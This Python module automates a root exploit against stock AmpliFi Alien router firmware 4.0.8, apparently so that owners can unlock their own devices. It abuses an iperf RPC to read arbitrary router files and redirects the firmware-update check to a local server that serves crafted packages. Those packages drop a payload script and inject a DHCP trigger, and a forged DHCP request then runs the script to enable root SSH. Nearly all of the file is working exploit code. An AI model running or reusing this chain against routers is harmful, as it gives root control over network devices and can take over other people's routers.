"""Root access on stock AmpliFi Alien firmware 4.0.8.

This automates the local method from DSGM-GMSD/amplifi-alien-root. It needs
LAN access, the router admin password, iperf3 and openssl on this computer.
Nothing here touches NAND; it only sets the persistent SSH flag in prst/misc.
"""
from __future__ import annotations

import contextlib
import hashlib
import io
import json
import os
import shutil
import socket
import subprocess
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Callable

from .router import RouterSSH, RouterError, tcp_open, try_ssh_login
from .vendor.alienroot import alien_rpc, make_pkgs, trigger_dhcp, web_client

DEFAULT_UPDATE_URL = "https://www.ubnt.com/update/amplifi/check/"
DEFAULT_UPDATE_CHANNEL = "stable"


def missing_root_tools() -> list[str]:
    missing = []
    if shutil.which("iperf3") is None:
        missing.append("iperf3")
    if shutil.which("openssl") is None:
        missing.append("openssl")
    return missing


class _PackageServer(ThreadingHTTPServer):
    daemon_threads = True

    def __init__(self, addr: tuple[str, int], state: dict):
        self.state = state
        super().__init__(addr, _PackageHandler)


class _PackageHandler(BaseHTTPRequestHandler):
    def log_message(self, *_args: object) -> None:
        return

    def do_GET(self) -> None:  # noqa: N802
        server: _PackageServer = self.server  # type: ignore[assignment]
        state = server.state
        path = self.path.split("?", 1)[0]
        if path.rstrip("/") == "/check":
            body = json.dumps({
                "filterdns": {
                    "version": state["version"],
                    "file": f"http://{state['pc_ip']}:{state['port']}/{state['pkg']}",
                }
            }, separators=(",", ":")).encode() + b"\n"
        elif path.lstrip("/") in state["packages"]:
            body = state["packages"][path.lstrip("/")]
        else:
            self.send_response(404)
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", "application/json" if path.rstrip("/") == "/check" else "application/octet-stream")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def _rpc_session(host: str, password: str) -> alien_rpc.AlienSession:
    session = alien_rpc.AlienSession(host, port=9016, timeout=20.0)
    with contextlib.redirect_stdout(io.StringIO()):
        session.connect(password)
    return session


def _reset_update_config(host: str, password: str) -> None:
    session = _rpc_session(host, password)
    try:
        stamp = str(int(time.time() * 1_000_000))
        with contextlib.redirect_stdout(io.StringIO()):
            session.call("FwUpdate", "SetFwUpdateConfig", {
                "distributed_config": {"LastUpdateTimestamp": stamp},
                "fw_update_config": {
                    "url": DEFAULT_UPDATE_URL,
                    "channel": DEFAULT_UPDATE_CHANNEL,
                },
            })
    finally:
        session.close()


def _reverse_read(host: str, password: str, remote_path: str,
                  local_path: Path, timeout: float = 25.0) -> bytes:
    """Read a router file with Device.RunIperf and a local iperf3 client."""
    if shutil.which("iperf3") is None:
        raise RouterError("iperf3 is required on this computer for the root step")
    result: dict = {}

    def serve() -> None:
        try:
            session = _rpc_session(host, password)
            try:
                with contextlib.redirect_stdout(io.StringIO()):
                    result["response"] = session.call("Device", "RunIperf", {
                        "timeout": 45,
                        "args": ["-s", "-p", "5201", "-1", "-F", remote_path],
                    })
            finally:
                session.close()
        except Exception as exc:  # noqa: BLE001
            result["error"] = exc

    worker = threading.Thread(target=serve, daemon=True)
    worker.start()
    # Give the router-side iperf3 server time to listen. Do not probe the port
    # with a TCP connection: -1 accepts one client and would exit immediately.
    time.sleep(2.5)
    if "error" in result:
        raise RouterError(f"Router iperf3 server failed: {result['error']}")
    if local_path.exists():
        local_path.unlink()
    proc = subprocess.run(
        ["iperf3", "-c", host, "-p", "5201", "-t", "1", "-R", "-F", str(local_path)],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )
    worker.join(timeout=10)
    if "error" in result:
        raise RouterError(f"Router read-back failed: {result['error']}")
    if proc.returncode != 0 or not local_path.is_file():
        detail = proc.stderr.decode("utf-8", "replace").strip().splitlines()
        raise RouterError(f"iperf3 read-back failed: {detail[-1] if detail else proc.returncode}")
    return local_path.read_bytes()


def _send_dhcp_request(host: str, pc_ip: str) -> None:
    req_ip = ".".join(host.split(".")[:3] + ["222"])
    bcast = ".".join(host.split(".")[:3] + ["255"])
    mac = bytes.fromhex("0200deadbeef")
    for dest in ((host, 67), (bcast, 67), ("255.255.255.255", 67)):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            sock.bind((pc_ip, 0))
            pkt = trigger_dhcp.build_pkt(3, mac, 0x4D4F55, req_ip, host)
            sock.sendto(pkt, dest)
        finally:
            sock.close()
        time.sleep(0.3)


def run_root_method(host: str, pc_ip: str, password: str,
                    log: Callable[[str, str], None]) -> None:
    missing = missing_root_tools()
    if missing:
        raise RouterError("Missing tools for the root step: " + ", ".join(missing))
    if not password:
        raise RouterError("The router admin password is required for the root step")

    work_dir = Path(tempfile.mkdtemp(prefix="alien-root-"))
    server: _PackageServer | None = None
    reset_needed = False
    try:
        log("info", "Reading the original DHCP configuration")
        dhcp_path = work_dir / "dhcp.orig"
        dhcp_base = _reverse_read(host, password, "/etc/config/dhcp", dhcp_path)
        if b"config odhcpd 'odhcpd'" not in dhcp_base:
            raise RouterError("The file at /etc/config/dhcp does not have the expected odhcpd section")

        log("info", "Building the two temporary update packages")
        payload = (Path(make_pkgs.__file__).with_name("payload.sh")).read_bytes()
        version_a = f"9.9.{int(time.time()) % 700 + 100}"
        version_b = f"9.9.{int(time.time()) % 700 + 101}"
        _plain_a, pkg_a, _digest = make_pkgs.build_run_a(
            payload, version_a, make_pkgs.DEFAULT_KEY
        )
        _plain_b, pkg_b = make_pkgs.build_run_b(
            dhcp_base, version_b, make_pkgs.DEFAULT_KEY
        )

        state = {
            "pc_ip": pc_ip,
            "port": 0,
            "packages": {"pkgA.bin": pkg_a, "pkgB.bin": pkg_b},
            "pkg": "pkgA.bin",
            "version": version_a,
        }
        try:
            server = _PackageServer((pc_ip, 0), state)
        except OSError as exc:
            raise RouterError(
                f"Cannot listen on PC address {pc_ip}. Check the PC LAN IP and firewall."
            ) from exc
        state["port"] = server.server_address[1]
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        log("info", f"Serving update files on {pc_ip}:{state['port']}")

        url = f"http://{pc_ip}:{state['port']}/check/"
        stamp = str(int(time.time() * 1_000_000))
        session = _rpc_session(host, password)
        reset_needed = True
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                session.call("FwUpdate", "SetFwUpdateConfig", {
                    "distributed_config": {"LastUpdateTimestamp": stamp},
                    "fw_update_config": {"url": url, "channel": "beta"},
                })
            log("info", "Run A: requesting the temporary package")
            with contextlib.redirect_stdout(io.StringIO()):
                session.call("FwUpdate", "CheckForFwUpdate", {})

            script_path = work_dir / "evilA.sh"
            payload_hash = hashlib.sha256(payload).hexdigest()
            deadline = time.time() + 30
            matched = False
            while time.time() < deadline:
                time.sleep(2)
                try:
                    _reverse_read(host, password, "/tmp/dns-filter-db/tools/evil.sh",
                                  script_path)
                except RouterError:
                    continue
                if script_path.is_file() and hashlib.sha256(script_path.read_bytes()).hexdigest() == payload_hash:
                    matched = True
                    break
            if not matched:
                raise RouterError("Run A did not extract the expected script. The stock firmware may differ from 4.0.8.")

            log("info", "Run B: applying the temporary DHCP trigger")
            state["pkg"] = "pkgB.bin"
            state["version"] = version_b
            with contextlib.redirect_stdout(io.StringIO()):
                session.call("FwUpdate", "CheckForFwUpdate", {})

            dhcp_after = work_dir / "dhcp.after"
            deadline = time.time() + 25
            changed = False
            while time.time() < deadline:
                time.sleep(2)
                try:
                    _reverse_read(host, password, "/etc/config/dhcp", dhcp_after)
                except RouterError:
                    continue
                if b"leasetrigger" in dhcp_after.read_bytes() and b"dns-filter-db" in dhcp_after.read_bytes():
                    changed = True
                    break
            if not changed:
                raise RouterError("Run B did not change /etc/config/dhcp as expected")
        finally:
            session.close()

        log("info", "Restarting DHCP and triggering the root payload")
        with contextlib.redirect_stdout(io.StringIO()):
            cookie, _token = web_client.login(host, password)
            web_client.restart_dhcp(host, cookie)
        _send_dhcp_request(host, pc_ip)

        deadline = time.time() + 20
        root_ssh = None
        while time.time() < deadline:
            time.sleep(1)
            if not tcp_open(host, 22):
                continue
            ssh, _detail = try_ssh_login(host, password, usernames=("ubnt",), timeout=5)
            if ssh is not None:
                _rc, out, _err = ssh.run("id -u", timeout=10)
                if out.strip() == "0":
                    root_ssh = ssh
                    break
                ssh.close()
        if root_ssh is None:
            raise RouterError("SSH did not come up as root. Check the router and try again.")
        root_ssh.close()
        _reset_update_config(host, password)
        reset_needed = False
        log("ok", "Root SSH is ready on stock 4.0.8 (user ubnt, uid 0)")
    finally:
        if server is not None:
            server.shutdown()
            server.server_close()
        if reset_needed:
            try:
                _reset_update_config(host, password)
            except Exception:  # noqa: BLE001
                pass
        shutil.rmtree(work_dir, ignore_errors=True)
